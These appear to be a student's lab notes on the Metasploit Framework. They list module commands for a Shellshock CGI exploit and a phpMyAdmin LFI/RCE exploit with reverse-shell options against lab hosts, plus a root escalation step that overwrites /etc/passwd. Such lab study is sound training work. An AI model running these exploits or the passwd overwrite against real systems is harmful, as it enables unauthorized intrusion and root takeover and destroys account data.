## Metasploit Usage

* Start metasploit: `sudo msfconsole`
* Use cupcake exploit: `use exploit/multi/http/apache_mod_cgi_bash_env_exec`
* Show options: `options`
  * Set host: `set RHOSTS 10.0.5.23`
  * Set target uri: `set TARGETURI /cgi-bin/status`
  * Set lhost: `set LHOST wg0`
  * Set lport: `set LPORT 443`
* Execute the exploit: `exploit`
* Go to background session: `background`
* List all sessions: `sessions -i`
* Exit background: `sessions -i 1`
* Drop a shell: `shell`

#### Payloads:
* Show payloads: `show payloads`
* Set payload: `set payload PAYLOAD`

***

## Exploiting Nancurinir via Metasploit:
* Use the exploit: ` use exploit/multi/http/phpmyadmin_lfi_rce`

#### Set Options:
* RHOST: `set RHOST 10.0.5.32`
* LHOST: `set LHOST wg0`
* LPORT: `set LPORT 80`
* RPORT: `set RPORT 80`
* USERNAME: `set USERNAME gandalf`
* PASSWORD: `set PASSWORD PASSWORD_FOR_GANDALF`

#### Elevate to Root:
* Once foothold is gained, use these commands to elevate to root
  * `echo root::0:0:root:/root:/bin/bash > /etc/passwd`
  * `su`

***

Reflection:
Below is a link to my reflection for this lab

* [[Lab 11.1: Metasploit Framework Reflection]]
